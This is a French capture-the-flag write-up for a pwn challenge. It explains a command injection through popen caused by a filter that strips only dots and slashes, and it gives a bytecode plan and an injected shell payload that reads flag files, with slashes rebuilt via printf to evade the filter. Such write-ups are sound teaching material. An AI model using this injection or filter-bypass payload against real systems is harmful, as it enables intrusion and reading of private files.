# komisergio--koutammakou (pwn, 500) — writeup

**Flag : `NCTF{REDACTED}`**

## Architecture
Binaire statique non-PIE, pas de seccomp. Le programme lit un « plan » (bytecode VM, max 800 octets) dans une page partagée, puis `fork` 3 ouvriers partageant les pages `MAP_SHARED` :
- **apprenti** : exécute le bytecode (registre `reg`, page `mem`, 4 `slots` de 0xff) ;
- **garde-matériaux** : écrit des fichiers (non utilisé) ;
- **contremaître** : `popen("../<name>")` où `<name>` vient de `slot1` ; la 1re ligne de stdout est capturée par `fgets` dans **slot2** ;
- **père** : dispatche les `peer_call` (type 0 = imprime slot0 sur le socket ; type 5 = exec).

## Vulnérabilité : injection de commande (popen)
`sanitize_name()` **ne retire que `.` et `/`** : tous les métacaractères shell (`;`, `$`, espace, `*`, `>`, `{}`…) survivent. Le contrôle exige un nom commençant par `date` **et** que le MD5 de `../date` réel corresponde au sceau compilé (`cf08b6c953aafe6e6455d6ed13584d94`) — le sceau **ne porte jamais sur le nom fourni**. Donc `date;<cmd>` passe, et le père exécute `popen("../date;<cmd>")` ⇒ **RCE**.

Le flag `NCTF{REDACTED}` (strings / `decorative_fanion()`) est un **leurre** documenté.

## Plan bytecode
```
0x08 [len] <name>      push name -> mem (reg = 0x800-len)
0x09 [len] 0x01        name -> slot1 (nom de l'outil)
0x0c 0x05 0x00         exec popen("../<name>") ; 1re ligne stdout -> slot2
0x0b 0x02 0x00         slot2 -> slot0
0x0c 0x00 0xfe         imprime slot0 (254 o) -> socket
0x13                   halt
```

## Trois pièges (dont 2 d'exfiltration)
1. **scanf vs read** : `scanf("%d")` bufferise et avale le plan ⇒ `read(0)`=EOF, `prog_len=0`, la VM halte. Il faut envoyer la **taille**, **pauser ~1 s**, puis le plan dans un paquet séparé.
2. **Pas de `.` ni `/`** dans le nom ⇒ `/` généré par `$(printf '\57')`, lecture par globs (`flag*`).
3. **stderr non relayé au client** (wrapper TLS `ncat --ssl` ne transmet que stdout) ⇒ exfiltrer par **stdout** : on renvoie la sortie de `../date` vers stderr (`date 1>&2`) pour que le **flag soit la 1re ligne de stdout** (seule capturée par `fgets` → slot2), puis slot2→slot0 et `peer_call 0` imprime slot0 sur le socket.

## Payload
```
name = "date 1>&2;cat flag* /flag* /*flag*;find / -maxdepth 4 -iname 'flag*' -exec cat {} +"
```
(les `/` via `$(printf '\57')`, 125 octets ≤ 255).

Instance live TLS : `python3 solve.py 34uxvxxfeqbdipih.t.ctf.tg 1337 --ssl`. Le flag est renvoyé 3 fois (cat cwd, cat /, find) → confirmation.
